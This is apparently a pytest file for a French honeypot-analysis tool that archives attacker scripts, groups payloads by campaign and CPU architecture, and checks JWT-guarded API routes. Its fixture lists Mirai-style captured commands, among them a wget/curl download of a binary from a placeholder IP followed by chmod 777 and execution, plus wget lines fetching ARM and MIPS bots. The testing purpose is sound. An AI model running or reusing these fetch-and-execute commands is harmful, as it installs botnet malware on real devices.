# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""#4519 : scripts reçus par les leurres archivés, dossier par campagne (toutes architectures), RAPPORT.md.

Tout est inerte : textes de test, octets factices ; rien n'est exécuté ni extrait sur disque."""
import hashlib
import importlib.util
import json
import stat
from pathlib import Path

from fastapi.testclient import TestClient

from sas_analyse import archives, regroupement, scripts, zipae
from secubox_core.auth import require_jwt

CAMP = "39e480d19c17f1bf"
IP = "198.51.100.7"
CMDS = ["enable", "sh",
        f"cd /tmp;rm -rf i;wget http://{IP}:43689/i ||curl -O http://{IP}:43689/i;chmod 777 i;./i",
        "/bin/busybox echo -e '\\x7f\\x45\\x4c\\x46' > /tmp/.d; /bin/busybox echo -ne '\\x01\\x02' >> /tmp/.d",
        "printf 'a\\nb' > /tmp/p",
        "cat > /tmp/s.sh << EOF", f"wget http://{IP}/bins/x.arm7", f"wget http://{IP}/bins/x.mpsl", "EOF"]


def hote(**k):
    s = {"id": "20261207T042938Z-04a1555d4f4f", "debut": "2026-12-07T04:29:38Z", "campagne": CAMP,
         "commandes": CMDS, "ioc": [{"genre": "url", "valeur": f"http://{IP}/bins/x.m68k"}]} | k
    return {"sessions": [s], "campagnes": [{"id": CAMP, "premiere": "2026-12-06T22:53:44Z", "script": CMDS[:3]}]}


def test_extraire_commandes_echo_printf_heredoc():
    ex = scripts.extraire(CMDS)
    genres = [g for g, _ in ex]
    assert genres[0] == "commandes" and genres.count("ecrit") == 3
    ecrits = [b for g, b in ex if g == "ecrit"]
    assert b"\x7fELF\n\x01\x02" in ecrits          # echo -e décodé, >> concatène, -n sans saut de ligne
    assert b"a\nb" in ecrits                        # printf décode
    assert any(b"x.arm7" in b and b"x.mpsl" in b for b in ecrits)  # heredoc
    assert scripts.extraire([]) == []


def test_archiver_dedoublonne_borne_et_droits(tmp_path):
    d = tmp_path / "scripts"
    idx = scripts.archiver(d, hote(), {})
    assert idx["scripts"]
    for sha, f in idx["scripts"].items():
        zp = d / f"{sha}.zip"
        assert stat.S_IMODE(zp.stat().st_mode) == 0o640
        z = dict(zipae.lire_tout(zp.read_bytes()))
        assert hashlib.sha256(z[sha]).hexdigest() == sha and "RAPPORT.md" in z
        assert IP not in z["RAPPORT.md"].decode()
        assert f["origines"][0]["site"] == "local" and f["origines"][0]["protocole"] == "telnet"
    assert IP not in json.dumps(idx)
    camp = [s for s, f in idx["scripts"].items() if f["genre"] == "campagne"]
    assert camp and scripts.par_campagne(idx)[CAMP]
    # deuxième passage : même session, rien de recompté ; nouvelle session ssh : compté une fois de plus
    idx2 = scripts.archiver(d, hote(), idx)
    assert all(f["nombre"] == 1 for f in idx2["scripts"].values())
    h = hote(id="20261207T050000Z-aaaaaaaaaaaa", protocole="ssh")
    idx3 = scripts.archiver(d, h, idx2)
    cmd = next(s for s, f in idx3["scripts"].items() if f["genre"] == "commandes")
    assert idx3["scripts"][cmd]["nombre"] == 2 and idx3["scripts"][cmd]["origines"][1]["protocole"] == "ssh"


def test_script_trop_gros_ignore(tmp_path, monkeypatch):
    monkeypatch.setattr(scripts, "TAILLE_MAX", 10)
    idx = scripts.archiver(tmp_path / "s", hote(), {})
    assert all(f["taille"] <= 10 for f in idx["scripts"].values()) and idx["ignores"] > 0
    assert not any(f["genre"] in ("commandes", "campagne") for f in idx["scripts"].values())


def test_arch_reelle_du_type_elf_pas_du_decor():
    # gk2 07/12 : un binaire elf-mips servi aux décors m68k, x86, armv7 — une seule architecture réelle
    assert regroupement.arch_ligne({"type": "elf-mips", "arch": "m68k"}) == "mips"
    assert regroupement.arch_ligne({"arch": "arm7"}) == "arm7"
    assert regroupement.arch_url("http://h/bins/mirai.arm7") == "arm7"
    assert regroupement.arch_url("http://h/x.mpsl") == "mpsl"
    assert regroupement.arch_url("http://h/i") == "inconnue"


def test_dossier_une_seule_architecture_et_urls_non_collectees(tmp_path):
    """Cause du dossier vide sur gk2 : une seule charge par campagne, alors que le zip exige deux architectures."""
    sha = "4" * 64
    d = {"t": "2026-12-06T08:49:20Z", "session": "ancienne-session", "url": f"http://{IP}:43689/i", "sha256": sha,
         "type": "elf-mips", "arch": "m68k", "taille": 10}
    hist = [(json.dumps(d).encode(), d)]
    h = hote()
    camps = [{"id": CAMP, "sha256": [], "urls": regroupement.propositions(h, hist)[CAMP]}]
    idx = scripts.archiver(tmp_path / "scripts", h, {})
    res = regroupement.dossiers(tmp_path / "reg", hist, camps, {}, scripts.par_campagne(idx))
    nom = f"campagne-{CAMP}"
    corps = res[nom].pop("corps")
    assert res[nom]["collectees"] == 1 and res[nom]["non_collectees"] == 3 and res[nom]["scripts"] >= 1
    assert set(corps["archis"]) == {"mips", "arm7", "mpsl", "m68k"}
    assert corps["archis"]["mips"]["collectes"][0]["sha256"] == sha  # rattachée par l'URL, session hors fenêtre
    assert all(n["statut"] == "non_collecte" for a in corps["archis"].values() for n in a["non_collectees"])
    texte = (tmp_path / "reg" / f"{nom}.json").read_text()
    assert IP not in texte
    md = archives.rapport_dossier(corps, camps[0])
    assert "non collecté" in md and IP not in md
    # aucun zip pour une seule architecture collectée, mais le dossier existe
    assert regroupement.construire(tmp_path / "reg", hist, camps, {}, lambda s: b"x") == {}


def test_regroupement_zip_porte_rapport(tmp_path):
    A, B = "a" * 64, "b" * 64
    clairs = {A: b"mips", B: b"arm"}
    lignes = [{"session": "s", "sha256": A, "type": "elf-mips"}, {"session": "s", "sha256": B, "type": "elf-arm"}]
    hist = [(json.dumps(x).encode(), x) for x in lignes]
    camps = [{"id": CAMP, "sha256": [A, B]}]
    rap = {f"campagne-{CAMP}": "# R\n", A: "# A\n"}
    regroupement.construire(tmp_path / "reg", hist, camps, {}, clairs.__getitem__, rap)
    z = dict(zipae.lire_tout((tmp_path / "reg" / f"campagne-{CAMP}.zip").read_bytes()))
    assert z["RAPPORT.md"] == b"# R\n" and z[f"mips/{A}.RAPPORT.md"] == b"# A\n"
    ino = (tmp_path / "reg" / f"campagne-{CAMP}.zip").stat().st_ino
    rap[A] = "# A modifié\n"  # l'analyse change : regénéré
    regroupement.construire(tmp_path / "reg", hist, camps, {}, clairs.__getitem__, rap)
    assert (tmp_path / "reg" / f"campagne-{CAMP}.zip").stat().st_ino != ino


def test_rapport_binaire_reprend_le_rapport_soc(tmp_path):
    sha = "c" * 64
    (tmp_path / f"rapport-{sha}.md").write_text("# Rapport SOC\n")
    r = {"versions_locales": {"code": "0.1.11", "clamav": "1.4", "yara": "4.5"}}
    md = archives.rapport_binaire(tmp_path, sha, r, [{"session": "s1", "t": "T", "type": "elf-arm", "arch": "x86"}],
                                  [{"id": CAMP, "sha256": [sha], "etat": "protegee", "evids": ["EVID-1"]}],
                                  [{"sha256": sha}], {CAMP: ["d" * 64]})
    assert md.startswith("# Rapport SOC") and "architecture arm (décor x86)" in md
    assert "Ban planifié" in md and "0.1.11" in md and "d" * 64 in md
    assert archives.ecrire(tmp_path, sha, lambda: [(sha, b"x")], md) is True
    assert archives.ecrire(tmp_path, sha, lambda: [(sha, b"x")], md) is False  # inchangé : pas de rechiffrement


def _api():
    spec = importlib.util.spec_from_file_location("sas_analyse_api_4519",
                                                  Path(__file__).resolve().parents[1] / "api" / "main.py")
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    return m


def test_api_gardes_et_noms(tmp_path, monkeypatch):
    main = _api()
    gardes = {r.path: [d.call for d in r.dependant.dependencies] for r in main.app.routes if hasattr(r, "dependant")}
    for p in ("/scripts", "/scripts/{sha}.zip", "/archives/{sha}.zip", "/regroupements/{nom}.json"):
        assert require_jwt in gardes[p], p
    monkeypatch.setattr(main, "ANALYSE", tmp_path)
    main.app.dependency_overrides[require_jwt] = lambda: {"sub": "admin"}
    try:
        c = TestClient(main.app)
        (tmp_path / "regroupements").mkdir()
        (tmp_path / "regroupements" / f"campagne-{CAMP}.json").write_text('{"regroupement": "x"}')
        assert c.get(f"/regroupements/campagne-{CAMP}.json").json() == {"regroupement": "x"}
        assert c.get("/regroupements/..%2fetat.json").status_code in (400, 404)
        assert c.get("/scripts/zz.zip").status_code == 400
        assert c.get(f"/scripts/{'a' * 64}.zip").status_code == 404
        assert c.get("/scripts").json()["scripts"] == {}
        (tmp_path / "archives").mkdir()
        (tmp_path / "archives" / f"{'b' * 64}.zip").write_bytes(b"PK")
        assert c.get(f"/archives/{'b' * 64}.zip").content == b"PK"
    finally:
        main.app.dependency_overrides.clear()
